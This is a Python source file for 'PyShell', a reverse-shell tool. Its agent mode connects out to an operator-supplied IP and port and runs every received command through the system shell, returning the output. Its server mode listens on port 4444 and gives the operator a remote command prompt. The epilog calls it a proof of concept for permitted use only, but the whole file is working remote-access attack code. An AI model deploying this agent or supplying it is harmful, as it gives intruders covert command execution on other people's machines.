# PyShell_server
import socket
import concurrent.futures 
import argparse
import shlex
import argparse
import os
import subprocess
import locale

class Agent():
    def __init__(self, ip, port):
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.socket.connect((ip, port))
        self.shell = Agent.Shell()

    def start(self):
        while True:
            cmd = self.socket.recv(1024)
            output = self.shell.execute(cmd.decode())
            print(output)
            self.socket.send(output)

    class Shell():
        def __init__(self):
            self.cwd = os.getcwd()

        def execute(self, command):
            try:    
                print(command)
                command = shlex.split(command)

                if command[0] == 'cd':
                    return self.cd(command)
                elif command[0] == 'pwd':
                    return self.pwd()
                elif command[0] == 'ls':
                    return self.ls().encode()

                output = subprocess.check_output(command, shell=True, cwd=self.cwd)
                return output
            
            except Exception as e:
                return str(e).encode()


        def cd(self, command):
            target_dir = command[1]
            self.cwd = os.path.abspath(os.path.join(self.cwd, target_dir))
            return self.cwd.encode()

        def pwd(self):
            return self.cwd.encode()
        
        def ls(self):
            # change code page to UTF-8 for this command and ask subprocess to give text
            cmd = 'chcp 65001 >nul & dir'
            output = subprocess.check_output(cmd, shell=True, cwd=self.cwd,
                                     text=True, encoding='utf-8', errors='replace')
            # output is a Python str (unicode)
            return output


class Server:
    def __init__(self, ip, port, max_workers=10):
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.bind((ip, port))
        self.server.listen(50)
        self.executor = concurrent.futures.ThreadPoolExecutor(max_workers=max_workers)
        print(f"[*] Listening on {ip}:{port}")
    
    def start(self):
        while True:
            client_socket, client_adress = self.server.accept()
            client_adress = f"{client_adress[0]}:{client_adress[1]}"
            print(f"[*] Accepted connection from {client_adress}")
            self.executor.submit(self.handle_socket, client_socket, client_adress)

    def handle_socket(self, client_socket, client_adress):
        try:
            print(f'[*] initialized connection with agent at{client_adress}')
            while True:
                req = input('PyS> ')
                client_socket.send(req.encode())
                response = client_socket.recv(1024)
                print(response.decode('utf-8'))

        except Exception as e:
            print(f"[*] {e}", flush=True)
        finally:
            client_socket.close()

def server(args):
    server = Server(args.bind, args.port)
    server.start()

def agent(args):
    agent = Agent(args.remote, args.port)
    agent.start()


#Creating argparsers
parser = argparse.ArgumentParser(
    prog='PyShell',
    description='Server and agent for remote shell access',
    epilog='This program is meant to be used as a proof of concept and should never be used on systems without explicit permission from its owner.')
sub_parser = parser.add_subparsers(dest='mode', required=True)

prs_serv = sub_parser.add_parser('server')
prs_serv.add_argument('-b', '--bind', help='Local adress to bind to', default='0.0.0.0')
prs_serv.add_argument('-p', '--port', help='Local port to bind to', default=4444, type=int)
prs_serv.set_defaults(func=server)

prs_agent = sub_parser.add_parser('agent')
prs_agent.add_argument('-r', '--remote', help='Remote IP to connect to')
prs_agent.add_argument('-p', '--port', help='Remote port to connect to', type=int)
prs_agent.set_defaults(func=agent)

args = parser.parse_args()
args.func(args)